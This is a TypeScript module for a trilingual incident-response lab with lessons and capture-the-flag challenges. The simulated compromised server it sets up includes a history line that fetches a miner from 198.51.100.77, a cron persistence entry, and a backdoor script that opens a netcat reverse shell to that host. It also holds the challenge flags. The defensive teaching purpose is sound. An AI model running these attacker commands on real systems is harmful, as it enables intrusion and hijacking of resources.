// Incident Response yönalişi: hodisaga javob — aniqlaş, to'xtatiş, tozalaş, hisobot (hammasi simulyatsiya)
import { getNode, resolvePath, type Tree } from '../terminal/fs';
import type { Shell } from '../terminal/core';
import type { Challenge, Check, Lesson, Text } from './recruit';

const t = (uz: string, en: string, ru: string): Text => ({ uz, en, ru });

const lesson = (
  id: string, command: string, full: string, syntax: string, what: Text, when: Text, task: Text,
  setup: Tree, check: Check, extra: Pick<Lesson, 'group'> = {},
): Lesson => ({ id, command, full, syntax, what, when, task, setup, check, ...extra });

const challenge = (id: string, difficulty: 1 | 2 | 3, points: number, title: Text, story: Text, task: Text, setup: Tree, hints: Text[], check: Check): Challenge => ({
  id, difficulty, points, title, story, task, setup, hints, check,
});

const out = (r: { output: string }) => r.output.trim();
const node = (s: Shell, path: string) => getNode(s.root, resolvePath(s.cwd, path, s.home));
const text = (s: Shell, path: string) => {
  const n = node(s, path);
  return n?.type === 'file' ? n.content : '';
};
const alive = (s: Shell, pid: number) => s.processes.some((p) => p.pid === pid);

const AUTH = [
  'Dec 05 10:01 sshd: Accepted password for agent from 10.0.0.2',
  'Dec 05 10:07 sshd: Failed password for root from 198.51.100.77',
  'Dec 05 10:08 sshd: Failed password for root from 198.51.100.77',
  'Dec 05 10:09 sshd: Failed password for root from 198.51.100.77',
  'Dec 05 10:11 sshd: Accepted password for root from 198.51.100.77',
  'Dec 05 10:15 sshd: Accepted password for agent from 10.0.0.2',
  '',
].join('\n');
const HISTORY = 'whoami\nwget http://198.51.100.77/xmrig -O /tmp/.x/xmrig\nchmod +x /tmp/.x/xmrig\necho "* * * * * nobody /tmp/.x/xmrig" > /etc/cron.d/update\nhistory -c\n';

// Hujumçi qoldirgan izlar: o'zi ishga tushadigan cron yozuvi va orqa eshik skripti
const lab = (extra: Tree = {}): Tree => ({
  'auth.log': AUTH,
  'history.txt': HISTORY,
  'cron.d': { update: '* * * * * nobody /tmp/.x/xmrig\n', backup: '0 3 * * * root /usr/local/bin/backup.sh\n' },
  'backdoor.sh': '#!/bin/sh\nnc -e /bin/sh 198.51.100.77 4444\n',
  ...extra,
});

export const irLessons: Lesson[] = [
  lesson('ps', 'ps aux', 'spot the odd process', 'ps aux',
    t('Hodisaga javob (Incident Response) — hujum bölganda tartibli harakat qilish. Birinchi savol: serverda nima ishlab turibdi? ps aux hamma jarayonni, egasi va CPU yukini körsatadi. 97% CPU yeyayotgan «xmrig» — kripto-qazuvçi (miner), ya\'ni server buzilgan.', 'Incident Response is acting in an orderly way when an attack happens. First question: what is running on the server? ps aux lists every process with its owner and CPU load. "xmrig" eating 97% CPU is a crypto miner, so the server is compromised.', 'Реагирование на инциденты (Incident Response) — упорядоченные действия при атаке. Первый вопрос: что работает на сервере? ps aux показывает все процессы, владельца и нагрузку на CPU. «xmrig» с 97% CPU — криптомайнер, сервер взломан.'),
    t('Server g\'alati sekin ishlayotganini payqaganingizda.', 'When you notice a server is oddly slow.', 'Когда замечаете, что сервер странно тормозит.'),
    t('Shubhali jarayonni (97% CPU) toping.', 'Find the suspicious process (97% CPU).', 'Найдите подозрительный процесс (97% CPU).'),
    lab(), (_s, line, r) => r.ok && /^ps\s+aux/.test(line) && out(r).includes('xmrig')),
  lesson('accepted', 'grep Accepted', 'who got in', 'grep Accepted auth.log',
    t('Kimdir muvaffaqiyatli kirganini «Accepted» qatorlari körsatadi. Odatdagi kirişlar qatorida notanish manzildan root ga kirişi — shubhali.', '"Accepted" lines show who successfully logged in. A root login from an unfamiliar address among the usual ones is suspicious.', 'Строки «Accepted» показывают, кто вошёл успешно. Вход root с незнакомого адреса среди обычных — подозрителен.'),
    t('Buzilişni tasdiqlaş: hujumçi haqiqatan kirdimi yoki faqat urindimi?', 'To confirm a breach: did the attacker actually get in or only try?', 'Чтобы подтвердить взлом: злоумышленник действительно вошёл или только пытался?'),
    t('auth.log dan muvaffaqiyatli kirişlarni ko\'rsating.', 'Show the successful logins in auth.log.', 'Покажите успешные входы в auth.log.'),
    lab(), (_s, line, r) => r.ok && /grep\s+Accepted\s+auth\.log/.test(line) && out(r).includes('Accepted password for root from 198.51.100.77')),
  lesson('timeline', 'grep | head', 'build a timeline', 'grep 198.51.100.77 auth.log',
    t('Hodisa tahlilining asosi — vaqt chizig\'i (timeline). Bir manzilning hamma izini ketma-ket ko\'rsangiz: avval parol tanlash urinişlari, keyin muvaffaqiyatli kiriş. Bu hujum qaçon boşlangani va qançalik davom etganini aytadi.', 'The core of incident analysis is a timeline. List every trace of one address in order: first password guessing attempts, then a successful login. It tells you when the attack began and how long it lasted.', 'Основа анализа инцидента — хронология (timeline). Выведите все следы одного адреса по порядку: сначала подбор паролей, затем успешный вход. Так видно, когда атака началась и сколько длилась.'),
    t('Hisobotda «hujum soat nechada boshlandi» degan savolga javob beriş uchun.', 'To answer "when did the attack start?" in the report.', 'Чтобы в отчёте ответить на вопрос «когда началась атака?».'),
    t('198.51.100.77 manzilining hamma qatorlarini ko\'rsating.', 'Show every line for 198.51.100.77.', 'Покажите все строки адреса 198.51.100.77.'),
    lab(), (_s, line, r) => r.ok && /grep\s+198\.51\.100\.77\s+auth\.log/.test(line) && out(r).split('\n').length === 4, { group: 'detect' }),
  lesson('history', 'cat history.txt', 'what did they run', 'cat history.txt',
    t('Hujumçi kirgach nima qilgani buyruqlar tarixida qoladi. Bu yerda u miner yuklab, o\'zi ishga tushadigan cron yozuvini yaratgan va tarixni tozalashga uringan. Har bir buyruq — «hujumçi niyati» haqida dalil.', 'What the attacker did after getting in stays in the command history. Here they downloaded a miner, created a self-starting cron entry and tried to wipe the history. Each command is evidence of intent.', 'Что делал злоумышленник после входа, остаётся в истории команд. Здесь он скачал майнер, создал запись cron для автозапуска и попытался стереть историю. Каждая команда — улика намерений.'),
    t('«Hujumçi serverda nima o\'zgartirdi?» — tozalaşdan oldin shuni bilişimiz kerak.', '"What did the attacker change?" We must know before cleaning up.', '«Что изменил атакующий?» — это нужно знать до очистки.'),
    t('history.txt ni o\'qing.', 'Read history.txt.', 'Прочитайте history.txt.'),
    lab(), (_s, line, r) => r.ok && /cat\s+history\.txt/.test(line) && out(r).includes('/etc/cron.d/update'), { group: 'detect' }),
  lesson('kill', 'kill', 'stop the process', 'kill 1337',
    t('Ushlab qolişning (containment) birinchi qadami: zarar davom etmasin. kill PID jarayonni to\'xtatadi. Dalilni yöqotmaslik uçun avval ps natijasini yozib qöying.', 'The first containment step: stop the damage from continuing. kill PID stops a process. Record the ps output first so you do not lose evidence.', 'Первый шаг сдерживания (containment): чтобы ущерб не продолжался. kill PID останавливает процесс. Сначала запишите вывод ps, чтобы не потерять улики.'),
    t('Zarar to\'xtamaguncha qolgan ishlar (tozalaş, tiklaş) bekor.', 'Until the damage stops, cleanup and recovery are pointless.', 'Пока ущерб не остановлен, очистка и восстановление бессмысленны.'),
    t('xmrig (PID 1337) ni to\'xtating.', 'Stop xmrig (PID 1337).', 'Остановите xmrig (PID 1337).'),
    lab(), (s, line) => /^(sudo\s+)?kill\s+(-9\s+)?1337/.test(line) && !alive(s, 1337), { group: 'defend' }),
  lesson('block', 'ufw deny from', 'cut the attacker off', 'sudo ufw deny from 198.51.100.77',
    t('Jarayonni to\'xtatgan bilan hujumçi qayta kirib olişi mumkin. Manzilini firewall da bloklaşingiz kerak.', 'Stopping the process is not enough: the attacker can simply come back. Block their address on the firewall.', 'Остановить процесс недостаточно: злоумышленник может вернуться. Заблокируйте его адрес на файрволе.'),
    t('Ushlab qolişning ikkinchi qismi: kirish yo\'lini yopiş.', 'The second half of containment: close the way in.', 'Вторая половина сдерживания: закрыть путь внутрь.'),
    t('198.51.100.77 ni bloklang.', 'Block 198.51.100.77.', 'Заблокируйте 198.51.100.77.'),
    lab(), (s, line) => /^sudo\s+ufw\s+deny\s+from\s+198\.51\.100\.77/.test(line) && s.firewall.rules.includes('198.51.100.77 DENY'), { group: 'defend' }),
  lesson('hash', 'sha256sum', 'preserve evidence', 'sha256sum auth.log',
    t('Dalil o\'zgarmaganini isbotlaş uchun uning hash\'ini (barmoq izini) yozib qöyamiz. Keyin kimdir «log o\'zgartirilgan» desa, hash bir xil ekanini körsatasiz. Tozalaşdan OLDIN dalilni saqlang.', 'To prove evidence was not altered we record its hash (fingerprint). If someone later claims the log was edited, the matching hash proves otherwise. Preserve evidence BEFORE cleaning up.', 'Чтобы доказать, что улика не менялась, записываем её хеш (отпечаток). Если позже скажут, что лог правили, совпавший хеш докажет обратное. Сохраняйте улики ДО очистки.'),
    t('Sud yoki ichki tekşiruv uchun dalil zanjiri (chain of custody).', 'For court or an internal investigation: the chain of custody.', 'Для суда или внутреннего расследования: цепочка хранения улик.'),
    t('auth.log ning SHA-256 hash\'ini oling.', 'Get the SHA-256 hash of auth.log.', 'Получите SHA-256 хеш auth.log.'),
    lab(), (_s, line, r) => r.ok && /^sha256sum\s+auth\.log/.test(line) && /^[0-9a-f]{64}\s/.test(out(r)), { group: 'recover' }),
  lesson('rmcron', 'rm', 'remove persistence', 'rm cron.d/update',
    t('Hujumçi o\'zini tizimda mustahkamlaydi (persistence): cron yozuvi serverni qayta yoqsangiz ham mineri qayta ishga tushiradi. Jarayonni to\'xtatish yetmaydi — shu yozuvni ham öçirişingiz (eradication) kerak.', 'Attackers dig in (persistence): a cron entry restarts the miner even after a reboot. Stopping the process is not enough; you must remove that entry too (eradication).', 'Злоумышленник закрепляется (persistence): запись cron перезапустит майнер даже после перезагрузки. Остановки процесса мало — нужно удалить и эту запись (eradication).'),
    t('Tozalaşdan keyin hujumçi qayta kirmasligi uchun barcha «mixlar»ni olib tashlaş.', 'Removing every "nail" so the attacker cannot return after cleanup.', 'Удаление всех «гвоздей», чтобы атакующий не вернулся после очистки.'),
    t('Hujumçi qoldirgan cron yozuvini (cron.d/update) öçiring.', 'Delete the cron entry the attacker left (cron.d/update).', 'Удалите запись cron, оставленную атакующим (cron.d/update).'),
    lab(), (s, line) => /^rm\s/.test(line) && !node(s, 'cron.d/update') && !!node(s, 'cron.d/backup'), { group: 'recover' }),
  lesson('report', 'echo >', 'write the report', 'echo "Root login from 198.51.100.77 at 10:11" > report.txt',
    t('Hodisa yopilgach hisobot yoziladi: nima bölgan, qaçon, qanday topildi, nima qilindi. echo "matn" > fayl yangi faylga yozadi. Hisobot kelajakda xuddi shu xatoning oldini oladi.', 'Once the incident is closed a report is written: what happened, when, how it was found and what was done. echo "text" > file writes a new file. The report prevents the same mistake next time.', 'После закрытия инцидента пишут отчёт: что произошло, когда, как найдено и что сделано. echo "текст" > файл записывает новый файл. Отчёт предотвращает ту же ошибку в будущем.'),
    t('Har bir hodisadan keyin «post-mortem» yig\'ilişi shu hisobotga tayanadi.', 'Every post-mortem meeting after an incident leans on this report.', 'Каждое post-mortem совещание после инцидента опирается на этот отчёт.'),
    t('report.txt ga «Root login from 198.51.100.77 at 10:11» deb yozing.', 'Write "Root login from 198.51.100.77 at 10:11" into report.txt.', 'Запишите «Root login from 198.51.100.77 at 10:11» в report.txt.'),
    lab(), (s, line) => /^echo\s/.test(line) && text(s, 'report.txt').includes('Root login from 198.51.100.77 at 10:11'), { group: 'recover' }),
];

const FLAG = { identify: 'CT{198_51_100_77}', timeline: 'CT{10_11}' };

export const irChallenges: Challenge[] = [
  challenge('identify', 1, 150,
    t('Hujumçi kim?', 'Who is the intruder?', 'Кто злоумышленник?'),
    t('Monitoring signal berdi: serverda g\'alati faoliyat. auth.log ni tahlil qiling.', 'Monitoring raised an alert: odd activity on the server. Analyse auth.log.', 'Мониторинг подал сигнал: на сервере странная активность. Проанализируйте auth.log.'),
    t('root ga muvaffaqiyatli kirgan notanish manzilni toping; nuqtalarni _ ga almaştirib yuboring: submit CT{1_2_3_4}.', 'Find the unfamiliar address that logged in to root successfully and submit it with _ for dots: submit CT{1_2_3_4}.', 'Найдите незнакомый адрес, успешно вошедший под root, и отправьте с _ вместо точек: submit CT{1_2_3_4}.'),
    lab(),
    [t('grep Accepted auth.log', 'grep Accepted auth.log', 'grep Accepted auth.log')],
    (_s, line) => line === `submit ${FLAG.identify}`),
  challenge('breach', 2, 250,
    t('Buzilish vaqti', 'Time of the breach', 'Время взлома'),
    t('Rahbariyat so\'radi: «Hujumçi aniq qaçon kirdi?» Vaqt chizig\'ini tuzing.', 'Management asks: "When exactly did the attacker get in?" Build the timeline.', 'Руководство спрашивает: «Когда именно вошёл атакующий?» Постройте хронологию.'),
    t('Hujumçi root ga kirgan vaqtni (soat va daqiqa) toping: 10:11 → submit CT{10_11}.', 'Find the time the attacker logged in as root (hour and minute): 10:11 → submit CT{10_11}.', 'Найдите время входа атакующего под root (часы и минуты): 10:11 → submit CT{10_11}.'),
    lab(),
    [t('Hujumçi manzili bo\'yicha grep qiling.', 'grep for the attacker address.', 'Сделайте grep по адресу атакующего.')],
    (_s, line) => line === `submit ${FLAG.timeline}`),
  challenge('contain', 2, 300,
    t('Ushlab qoling', 'Contain it', 'Сдержите атаку'),
    t('Miner hamon ishlayapti, hujumçi esa tarmoqda. Zarar kengayishidan oldin to\'xtating.', 'The miner is still running and the attacker is still on the network. Stop it before the damage grows.', 'Майнер всё ещё работает, а атакующий в сети. Остановите, пока ущерб не вырос.'),
    t('xmrig (PID 1337) ni to\'xtating va hujumçi manzilini bloklang.', 'Stop xmrig (PID 1337) and block the attacker address.', 'Остановите xmrig (PID 1337) и заблокируйте адрес атакующего.'),
    lab(),
    [t('kill va ufw deny from.', 'kill and ufw deny from.', 'kill и ufw deny from.')],
    (s) => !alive(s, 1337) && s.firewall.rules.length === 1 && s.firewall.rules[0] === '198.51.100.77 DENY'),
  challenge('cleanup', 3, 400,
    t('To\'liq tozalash', 'Full cleanup', 'Полная очистка'),
    t('Hujumçi ikki «mix» qoldirgan: cron.d/update (miner qayta ishga tushadi) va backdoor.sh (orqa eshik). Qonuniy cron.d/backup tegmasdan qolsin.', 'The attacker left two "nails": cron.d/update (restarts the miner) and backdoor.sh (a back door). The legitimate cron.d/backup must stay.', 'Злоумышленник оставил два «гвоздя»: cron.d/update (перезапускает майнер) и backdoor.sh (чёрный ход). Законный cron.d/backup должен остаться.'),
    t('Ikkala zararli faylni öçiring, lekin cron.d/backup ni saqlab qoling.', 'Delete both malicious files but keep cron.d/backup.', 'Удалите оба вредоносных файла, но оставьте cron.d/backup.'),
    lab(),
    [t('Ikki marta rm.', 'rm twice.', 'rm дважды.')],
    (s, line) => /^rm\s/.test(line) && !node(s, 'cron.d/update') && !node(s, 'backdoor.sh') && !!node(s, 'cron.d/backup')),
];

export const irPlayground: Tree = lab({ 'readme.txt': 'Incident response lab: ps, grep auth.log, kill, ufw, cron.d. Type help.\n' });
